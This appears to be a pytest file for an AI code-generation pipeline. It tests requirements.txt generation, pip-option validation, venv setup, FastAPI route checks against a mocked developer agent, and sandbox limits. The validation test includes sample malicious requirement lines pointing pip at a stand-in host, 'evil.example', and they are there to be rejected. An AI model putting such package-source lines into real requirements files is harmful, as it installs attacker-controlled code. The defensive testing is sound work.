"""
tests/test_step14_runtime_g3.py
==============================
Tests for Step 14: Runtime Verification in Developer Stage & Gate G3:
1. Deterministic project/requirements.txt generation from AST imports (no python-jose).
2. Requirements validation rejecting python-jose and unsafe pip options.
3. Per-run .venv setup & pip install of requirements only.
4. Mocked DeveloperAgent producing an app missing a PUT route and an unincluded
   auth router -> Gate G3 fails with a clear message listing both.
5. App import failure inside .venv fails Gate G3.
6. Compliant FastAPI app passes Gate G3 (with route param & slash normalization).
7. Sandbox rules (DeveloperAgent writable_dirs=['src'], run_shell allowlist) remain strict.
"""

from __future__ import annotations

import json
import subprocess
import sysconfig
import venv
from pathlib import Path
from unittest.mock import MagicMock, patch

from agent.llm_client import LLMResponse, ToolCallRequest
from config import DEFAULT_MODEL, Config
from devfactory.agents.base import AgentContext
from devfactory.agents.coding import create_developer_agent
from devfactory.artifacts.store import ArtifactStore
from devfactory.observability.events import EventLogger
from devfactory.orchestrator import gates as gates_mod
from devfactory.orchestrator.gates import (
    derive_project_requirements,
    evaluate_gate_g3,
    get_venv_python,
    validate_requirements_lines,
    write_requirements_txt,
)
from tools.execution_tool import run_shell


def _venv_site_packages(venv_dir: Path) -> Path:
    """Return site-packages directory inside venv_dir across Windows/POSIX."""
    win_sp = venv_dir / "Lib" / "site-packages"
    if win_sp.exists():
        return win_sp
    py_ver = f"python{sysconfig.get_python_version()}"
    posix_sp = venv_dir / "lib" / py_ver / "site-packages"
    posix_sp.mkdir(parents=True, exist_ok=True)
    return posix_sp


def _install_offline_web_stubs(venv_python: Path) -> None:
    """
    Populate a test .venv with lightweight pure-Python fastapi, pydantic, and jwt packages
    (explicitly NOT installing jose/python-jose) so isolated .venv subprocesses execute real
    FastAPI route registration without requiring PyPI network access inside pytest.
    """
    venv_dir = venv_python.parent.parent
    sp = _venv_site_packages(venv_dir)
    sp.mkdir(parents=True, exist_ok=True)

    (sp / "fastapi.py").write_text(
        """
class APIRoute:
    def __init__(self, path: str, methods: set[str]):
        self.path = path
        self.methods = {m.upper() for m in methods}


class APIRouter:
    def __init__(self, prefix: str = "", tags=None):
        self.prefix = prefix.rstrip("/") if prefix != "/" else ""
        self.routes = []

    def _add(self, path: str, methods: list[str]):
        full = f"{self.prefix}{path}" if path.startswith("/") or not path else f"{self.prefix}/{path}"
        if not full:
            full = "/"
        self.routes.append(APIRoute(full, set(methods)))

        def decorator(fn):
            return fn

        return decorator

    def get(self, path: str, **kwargs):
        return self._add(path, ["GET"])

    def post(self, path: str, **kwargs):
        return self._add(path, ["POST"])

    def put(self, path: str, **kwargs):
        return self._add(path, ["PUT"])

    def delete(self, path: str, **kwargs):
        return self._add(path, ["DELETE"])

    def patch(self, path: str, **kwargs):
        return self._add(path, ["PATCH"])

    def include_router(self, router, prefix: str = "", **kwargs):
        extra = prefix.rstrip("/") if prefix != "/" else ""
        for r in router.routes:
            joined = f"{self.prefix}{extra}{r.path}"
            self.routes.append(APIRoute(joined, set(r.methods)))


class FastAPI(APIRouter):
    def __init__(self, **kwargs):
        super().__init__(prefix="")


def Depends(dep=None):
    return dep


class HTTPException(Exception):
    def __init__(self, status_code: int, detail: str = ""):
        self.status_code = status_code
        self.detail = detail


class _Status:
    HTTP_200_OK = 200
    HTTP_201_CREATED = 201
    HTTP_204_NO_CONTENT = 204
    HTTP_401_UNAUTHORIZED = 401
    HTTP_404_NOT_FOUND = 404


status = _Status()
""",
        encoding="utf-8",
    )

    (sp / "pydantic.py").write_text(
        "class BaseModel:\n"
        "    pass\n\n"
        "def Field(*args, **kwargs):\n"
        "    return None\n\n"
        "class EmailStr(str):\n"
        "    pass\n",
        encoding="utf-8",
    )

    (sp / "jwt.py").write_text(
        "def encode(payload, key, algorithm='HS256'):\n"
        "    return 'tok'\n\n"
        "def decode(token, key, algorithms=None):\n"
        "    return {'sub': 'user'}\n",
        encoding="utf-8",
    )


def _make_fast_venv_builder_class():
    """Return an EnvBuilder wrapper that skips slow ensurepip during mocked-pip tests."""
    real_builder = venv.EnvBuilder

    def fast_builder(*args, **kwargs):
        kwargs["with_pip"] = False
        return real_builder(*args, **kwargs)

    return fast_builder


def _make_run_env(tmp_path: Path, run_id: str) -> tuple[ArtifactStore, EventLogger, Config]:
    base_dir = tmp_path / "runs"
    store = ArtifactStore(run_id=run_id, base_dir=base_dir)
    store.artifacts_dir.mkdir(parents=True, exist_ok=True)
    store.project_dir.mkdir(parents=True, exist_ok=True)
    el = EventLogger(run_id=run_id, base_dir=base_dir)
    cfg = Config(
        groq_api_key="gsk_mock_valid_key",
        model_name=DEFAULT_MODEL,
        max_iterations=5,
        execution_timeout_seconds=10,
        require_user_approval=False,
        workspace_dir=store.project_dir,
        project_root=Path(__file__).resolve().parent.parent,
        max_tool_output_chars=4000,
        max_history_messages=15,
    )
    return store, el, cfg


def test_write_requirements_txt_from_imports_and_excludes_python_jose(tmp_path: Path):
    """requirements.txt is generated deterministically from imports used and never emits python-jose."""
    project_dir = tmp_path / "runs" / "run_req" / "project"
    src = project_dir / "src"
    tests = project_dir / "tests"
    src.mkdir(parents=True)
    tests.mkdir(parents=True)

    (src / "main.py").write_text(
        "import os\nimport sqlite3\nfrom fastapi import FastAPI\napp = FastAPI()\n",
        encoding="utf-8",
    )
    (src / "auth.py").write_text(
        "import jwt\nfrom jose import JWTError\n",
        encoding="utf-8",
    )
    (src / "models.py").write_text(
        "from pydantic import BaseModel, EmailStr\n",
        encoding="utf-8",
    )
    (src / "routers_books.py").write_text(
        "from src.models import BaseModel\n",
        encoding="utf-8",
    )
    (tests / "test_app.py").write_text(
        "import pytest\nimport httpx\n",
        encoding="utf-8",
    )

    packages, disallowed = derive_project_requirements(project_dir)
    req_path, written_pkgs, _ = write_requirements_txt(project_dir)
    content = req_path.read_text(encoding="utf-8")

    assert packages == written_pkgs
    assert disallowed == ["jose"]
    for expected in (
        "fastapi",
        "httpx",
        "uvicorn",
        "PyJWT",
        "pydantic",
        "email-validator",
        "pytest",
    ):
        assert expected in written_pkgs
        assert expected in content
    assert "python-jose" not in content.lower()
    assert "sqlite3" not in content
    assert "src" not in written_pkgs


def test_requirements_validation_rejects_python_jose_and_unsafe_pip_flags(tmp_path: Path):
    """Gate G3 validates requirements.txt before pip install and rejects python-jose and pip flags."""
    bad_lines = "\n".join(
        [
            "fastapi",
            "python-jose==3.3.0",
            "-e .",
            "-r extra.txt",
            "--extra-index-url https://evil.example/simple",
            "git+https://evil.example/pkg.git",
            "../local_wheel.whl",
        ]
    )
    valid, errors = validate_requirements_lines(bad_lines)
    assert valid == ["fastapi"]
    assert len(errors) == 6
    assert any("python-jose" in err for err in errors)
    assert any("pip option" in err for err in errors)
    assert any("unsafe requirement specifier" in err for err in errors)

    project_dir = tmp_path / "proj"
    (project_dir / "src").mkdir(parents=True)
    (project_dir / "src" / "main.py").write_text(
        '"""App."""\n\n\ndef ok() -> int:\n    """Return 1."""\n    return 1\n',
        encoding="utf-8",
    )
    (project_dir / "requirements.txt").write_text("fastapi\npython-jose\n-e .\n", encoding="utf-8")

    with patch("devfactory.orchestrator.gates._install_requirements_in_venv") as mock_install:
        gate = evaluate_gate_g3(project_dir)

    assert mock_install.call_count == 0
    assert gate.passed is False
    assert "python-jose" in gate.message
    assert "pip option" in gate.message


def test_per_run_venv_creation_and_pip_install_requirements_only(tmp_path: Path):
    """Gate G3 creates runs/<run_id>/project/.venv with pip and runs pip install -r requirements.txt only."""
    project_dir = tmp_path / "runs" / "run_venv" / "project"
    src = project_dir / "src"
    src.mkdir(parents=True)
    (src / "main.py").write_text(
        '"""Simple app module."""\n\n\ndef ping() -> str:\n    """Ping."""\n    return "pong"\n',
        encoding="utf-8",
    )
    (project_dir / "requirements.txt").write_text("PyJWT\n", encoding="utf-8")

    real_run = subprocess.run
    pip_commands: list[list[str]] = []

    def intercepted_run(cmd, *args, **kwargs):
        if isinstance(cmd, list) and "pip" in cmd and "install" in cmd:
            pip_commands.append([str(c) for c in cmd])
            return MagicMock(returncode=1, stdout="", stderr="Simulated offline pip failure")
        return real_run(cmd, *args, **kwargs)

    with patch("devfactory.orchestrator.gates.subprocess.run", side_effect=intercepted_run):
        gate = evaluate_gate_g3(project_dir)

    venv_dir = project_dir / ".venv"
    venv_py = get_venv_python(venv_dir)
    assert venv_dir.exists()
    assert venv_py.exists()
    assert len(pip_commands) == 1
    cmd = pip_commands[0]
    assert cmd[0] == str(venv_py)
    assert "-m" in cmd and "pip" in cmd and "install" in cmd
    assert "-r" in cmd and str((project_dir / "requirements.txt").resolve()) in cmd
    assert "-e" not in cmd
    assert gate.passed is False
    assert "Simulated offline pip failure" in gate.message


def test_mocked_developer_missing_put_route_and_unincluded_auth_router_fails_g3(tmp_path: Path):
    """
    Mocked DeveloperAgent writes a FastAPI app missing PUT /api/v1/books/{id}
    and leaving src/routers_auth.py unincluded in main.py -> G3 must fail clearly.
    """
    run_id = "run_missing_put_and_auth"
    store, el, cfg = _make_run_env(tmp_path, run_id)

    manifest = {
        "modules": ["models", "routers_auth", "routers_books", "main"],
        "files": [
            "src/models.py",
            "src/routers_auth.py",
            "src/routers_books.py",
            "src/main.py",
        ],
        "endpoints": [
            "POST /api/v1/login - Obtain JWT token",
            "GET /api/v1/books - List books",
            "POST /api/v1/books - Create book",
            "PUT /api/v1/books/{id} - Update book",
            "DELETE /api/v1/books/{id} - Delete book",
        ],
        "data_models": ["Book", "Token"],
        "requirement_map": {
            "R-001": ["src/routers_auth.py", "src/routers_books.py", "src/main.py"]
        },
        "architecture_notes": "FastAPI modular routers",
    }
    store.save_json("manifest", manifest)
    store.save_markdown("design", "# Design\nFastAPI modular routers.\n")

    file_codes = {
        "src/models.py": (
            '"""Models."""\n\n'
            "from pydantic import BaseModel\n\n\n"
            "class Book(BaseModel):\n"
            '    """Book entity."""\n\n'
            "    title: str\n"
        ),
        "src/routers_auth.py": (
            '"""Authentication router (intentionally unincluded in main.py)."""\n\n'
            "import jwt\n"
            "from fastapi import APIRouter\n\n"
            'router = APIRouter(prefix="/api/v1", tags=["auth"])\n\n\n'
            '@router.post("/login")\n'
            "def login() -> dict:\n"
            '    """Issue JWT token."""\n'
            '    return {"access_token": jwt.encode({"sub": "u"}, "sec")}\n'
        ),
        "src/routers_books.py": (
            '"""Books router (intentionally missing PUT /{book_id})."""\n\n'
            "from fastapi import APIRouter\n\n"
            'router = APIRouter(prefix="/api/v1/books", tags=["books"])\n\n\n'
            '@router.get("")\n'
            "def list_books() -> list:\n"
            '    """List books."""\n'
            "    return []\n\n\n"
            '@router.post("")\n'
            "def create_book() -> dict:\n"
            '    """Create book."""\n'
            '    return {"id": 1}\n\n\n'
            '@router.delete("/{book_id}")\n'
            "def delete_book(book_id: int) -> dict:\n"
            '    """Delete book."""\n'
            '    return {"deleted": book_id}\n'
        ),
        "src/main.py": (
            '"""Application entrypoint (intentionally omits routers_auth)."""\n\n'
            "from fastapi import FastAPI\n"
            "from src.routers_books import router as books_router\n\n"
            'app = FastAPI(title="Library API")\n'
            "app.include_router(books_router)\n"
        ),
    }

    written: set[str] = set()

    def mock_chat(messages, tools=None, temperature=0.2):
        user_text = str(messages[1].get("content", "")) if len(messages) > 1 else ""
        has_tool = any(m.get("role") == "tool" for m in messages)
        if not has_tool:
            for fname, code in file_codes.items():
                if fname in user_text and fname not in written:
                    written.add(fname)
                    return LLMResponse(
                        content=None,
                        tool_calls=[
                            ToolCallRequest(
                                id=f"call_{Path(fname).stem}",
                                tool_name="create_file",
                                arguments={"filename": fname, "content": code, "overwrite": True},
                            )
                        ],
                        prompt_tokens=200,
                        completion_tokens=60,
                        total_tokens=260,
                    )
        return LLMResponse(
            content="Done.", tool_calls=[], prompt_tokens=20, completion_tokens=5, total_tokens=25
        )

    mock_llm = MagicMock()
    mock_llm.format_tool_schema.return_value = []
    mock_llm.chat.side_effect = mock_chat

    def fake_install(venv_python: Path, req_file: Path, proj_dir: Path):
        _install_offline_web_stubs(venv_python)
        return True, None

    agent = create_developer_agent()
    ctx = AgentContext(
        run_id=run_id,
        task="Implement FastAPI app",
        store=store,
        stage="development",
        event_logger=el,
        config=cfg,
        llm_client=mock_llm,
    )

    with (
        patch.object(gates_mod.venv, "EnvBuilder", side_effect=_make_fast_venv_builder_class()),
        patch(
            "devfactory.orchestrator.gates._install_requirements_in_venv", side_effect=fake_install
        ),
    ):
        outcome = agent.run(ctx)

    req_file = store.project_dir / "requirements.txt"
    assert req_file.exists()
    req_lines = req_file.read_text(encoding="utf-8").splitlines()
    for pkg in ("fastapi", "httpx", "uvicorn", "PyJWT", "pytest"):
        assert pkg in req_lines
    assert "python-jose" not in "\n".join(req_lines).lower()

    assert (store.project_dir / ".venv").exists()
    assert outcome.success is False
    g3 = outcome.artifacts["gate_g3"]
    assert g3["passed"] is False
    details = g3["details"]
    assert details["app_imported"] is True
    assert "PUT /api/v1/books/{id}" in details["missing_routes"]
    assert "POST /api/v1/login" in details["missing_routes"]
    assert "src/routers_auth.py" in details["unincluded_routers"]
    assert "PUT /api/v1/books/{id}" in g3["message"]
    assert "src/routers_auth.py" in g3["message"]
    assert "CONTRACT CHECK failed" in g3["message"]


def test_gate_g3_fails_when_app_import_fails_in_venv(tmp_path: Path):
    """Gate G3 fails at step (b) when importing src.main raises ModuleNotFoundError in .venv."""
    run_id = "run_import_fail"
    store, _, _ = _make_run_env(tmp_path, run_id)
    src = store.project_dir / "src"
    src.mkdir(parents=True, exist_ok=True)

    store.save_json(
        "manifest",
        {
            "modules": ["auth", "main"],
            "files": ["src/auth.py", "src/main.py"],
            "endpoints": ["POST /api/v1/login"],
            "requirement_map": {"R-001": ["src/auth.py", "src/main.py"]},
        },
    )
    (src / "auth.py").write_text(
        '"""Auth module using disallowed jose."""\n\n'
        "from fastapi import APIRouter\n"
        "from jose import jwt\n\n"
        "router = APIRouter()\n\n\n"
        '@router.post("/api/v1/login")\n'
        "def login() -> dict:\n"
        '    """Login."""\n'
        '    return {"token": str(jwt)}\n',
        encoding="utf-8",
    )
    (src / "main.py").write_text(
        '"""Main entrypoint."""\n\n'
        "from fastapi import FastAPI\n"
        "from src.auth import router as auth_router\n\n"
        "app = FastAPI()\n"
        "app.include_router(auth_router)\n",
        encoding="utf-8",
    )
    write_requirements_txt(store.project_dir)

    def fake_install(venv_python: Path, req_file: Path, proj_dir: Path):
        _install_offline_web_stubs(venv_python)  # deliberately does NOT install jose
        return True, None

    with (
        patch.object(gates_mod.venv, "EnvBuilder", side_effect=_make_fast_venv_builder_class()),
        patch(
            "devfactory.orchestrator.gates._install_requirements_in_venv", side_effect=fake_install
        ),
    ):
        gate = evaluate_gate_g3(
            store.project_dir, manifest_path=store.artifacts_dir / "manifest.json"
        )

    assert gate.passed is False
    assert gate.details["app_imported"] is False
    assert "jose" in gate.message
    assert "failed to import" in gate.message


def test_mocked_developer_complete_fastapi_app_passes_g3(tmp_path: Path):
    """Compliant FastAPI app with included routers & normalized route params/slashes passes G3."""
    run_id = "run_valid_fastapi"
    store, el, cfg = _make_run_env(tmp_path, run_id)

    store.save_json(
        "manifest",
        {
            "modules": ["routers_auth", "routers_books", "main"],
            "files": ["src/routers_auth.py", "src/routers_books.py", "src/main.py"],
            "endpoints": [
                "POST /api/v1/login - Obtain JWT",
                "GET /api/v1/books - List",
                "PUT /api/v1/books/{id} - Update",
                "DELETE /api/v1/books/{id} - Delete",
            ],
            "requirement_map": {
                "R-001": ["src/routers_auth.py", "src/routers_books.py", "src/main.py"]
            },
        },
    )

    file_codes = {
        "src/routers_auth.py": (
            '"""Auth router."""\n\n'
            "import jwt\n"
            "from fastapi import APIRouter\n\n"
            'router = APIRouter(prefix="/api/v1")\n\n\n'
            '@router.post("/login")\n'
            "def login() -> dict:\n"
            '    """Login."""\n'
            '    return {"token": jwt.encode({"sub": "a"}, "k")}\n'
        ),
        "src/routers_books.py": (
            '"""Books router."""\n\n'
            "from fastapi import APIRouter\n\n"
            'router = APIRouter(prefix="/api/v1/books")\n\n\n'
            '@router.get("/")\n'
            "def list_books() -> list:\n"
            '    """List."""\n'
            "    return []\n\n\n"
            '@router.put("/{book_id}")\n'
            "def update_book(book_id: int) -> dict:\n"
            '    """Update."""\n'
            '    return {"id": book_id}\n\n\n'
            '@router.delete("/{book_id}")\n'
            "def delete_book(book_id: int) -> dict:\n"
            '    """Delete."""\n'
            '    return {"deleted": book_id}\n'
        ),
        "src/main.py": (
            '"""Main app."""\n\n'
            "from fastapi import FastAPI\n"
            "from src.routers_auth import router as auth_router\n"
            "from src.routers_books import router as books_router\n\n"
            'app = FastAPI(title="Library API")\n'
            "app.include_router(auth_router)\n"
            "app.include_router(books_router)\n"
        ),
    }

    written: set[str] = set()

    def mock_chat(messages, tools=None, temperature=0.2):
        user_text = str(messages[1].get("content", "")) if len(messages) > 1 else ""
        has_tool = any(m.get("role") == "tool" for m in messages)
        if not has_tool:
            for fname, code in file_codes.items():
                if fname in user_text and fname not in written:
                    written.add(fname)
                    return LLMResponse(
                        content=None,
                        tool_calls=[
                            ToolCallRequest(
                                id=f"c_{Path(fname).stem}",
                                tool_name="create_file",
                                arguments={"filename": fname, "content": code, "overwrite": True},
                            )
                        ],
                        prompt_tokens=150,
                        completion_tokens=50,
                        total_tokens=200,
                    )
        return LLMResponse(
            content="Done.", tool_calls=[], prompt_tokens=10, completion_tokens=5, total_tokens=15
        )

    mock_llm = MagicMock()
    mock_llm.format_tool_schema.return_value = []
    mock_llm.chat.side_effect = mock_chat

    def fake_install(venv_python: Path, req_file: Path, proj_dir: Path):
        _install_offline_web_stubs(venv_python)
        return True, None

    agent = create_developer_agent()
    ctx = AgentContext(
        run_id=run_id,
        task="Implement valid API",
        store=store,
        stage="development",
        event_logger=el,
        config=cfg,
        llm_client=mock_llm,
    )

    with (
        patch.object(gates_mod.venv, "EnvBuilder", side_effect=_make_fast_venv_builder_class()),
        patch(
            "devfactory.orchestrator.gates._install_requirements_in_venv", side_effect=fake_install
        ),
    ):
        outcome = agent.run(ctx)

    assert outcome.success is True, outcome.error
    g3 = outcome.artifacts["gate_g3"]
    assert g3["passed"] is True
    assert g3["details"]["missing_routes"] == []
    assert g3["details"]["unincluded_routers"] == []


def test_sandbox_rules_not_weakened(tmp_path: Path):
    """DeveloperAgent LLM write boundaries and run_shell sandbox restrictions remain enforced."""
    agent = create_developer_agent()
    assert agent.spec.writable_dirs == ["src"]

    cfg = Config(
        groq_api_key="gsk_mock",
        model_name=DEFAULT_MODEL,
        max_iterations=3,
        execution_timeout_seconds=5,
        require_user_approval=False,
        workspace_dir=tmp_path,
        project_root=Path(__file__).resolve().parent.parent,
        max_tool_output_chars=4000,
        max_history_messages=15,
    )
    registry = agent.build_scoped_registry(cfg)
    create_tool = registry.get_tool("create_file")
    assert create_tool is not None

    # LLM cannot write requirements.txt outside src/ directly
    res_root = create_tool.func(filename="requirements.txt", content="fastapi\n")
    assert res_root["success"] is False
    assert "Access denied" in res_root["error"] or "src" in res_root["error"]

    # run_shell still blocks pip install -r and arbitrary python -c flags
    shell_tool = registry.get_tool("run_shell")
    assert shell_tool is not None
    res_pip = shell_tool.func(command="pip install -r requirements.txt")
    assert res_pip["success"] is False
    res_py = shell_tool.func(command="python -c 'import os'")
    assert res_py["success"] is False
    # keep direct run_shell import exercised
    res_direct = run_shell("pip install -r requirements.txt", config=cfg)
    assert res_direct["success"] is False
